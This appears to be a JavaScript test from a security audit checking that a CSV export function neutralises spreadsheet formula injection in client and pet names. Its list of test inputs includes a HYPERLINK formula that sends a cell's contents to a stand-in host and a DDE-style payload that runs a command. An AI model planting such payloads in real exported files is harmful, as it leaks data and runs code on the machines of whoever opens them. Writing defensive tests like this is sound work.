// Security audit 2026-12-08 (ATK-12): a client controls his name and his dog's name, which land in the month CSV the
// business opens in Excel. A cell starting with = + - @ (or tab / carriage return) must not be read as a formula.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { transformSync } from 'esbuild'

const src = readFileSync(new URL('../../src/lib/export.ts', import.meta.url), 'utf8')
const fn = /function csvEscape[\s\S]*?\n}/.exec(src)[0]
const csvEscape = new Function(`${transformSync(fn, { loader: 'ts' }).code}; return csvEscape`)()

test('ATK-12: CSV cells that Excel would run as a formula are neutralised', () => {
  for (const evil of ['=HYPERLINK("https://evil.example/?d="&B5,"ver")', '+1+cmd|\' /C calc\'!A0', '-2+3', '@SUM(A1:A9)', '\t=1', '\r=1']) {
    const cell = csvEscape(evil).replace(/^"/, '')
    assert.ok(!/^[=+\-@\t\r]/.test(cell), `exported as a live formula: ${JSON.stringify(csvEscape(evil))}`)
  }
  assert.equal(csvEscape('Rex'), 'Rex', 'plain text untouched')
})
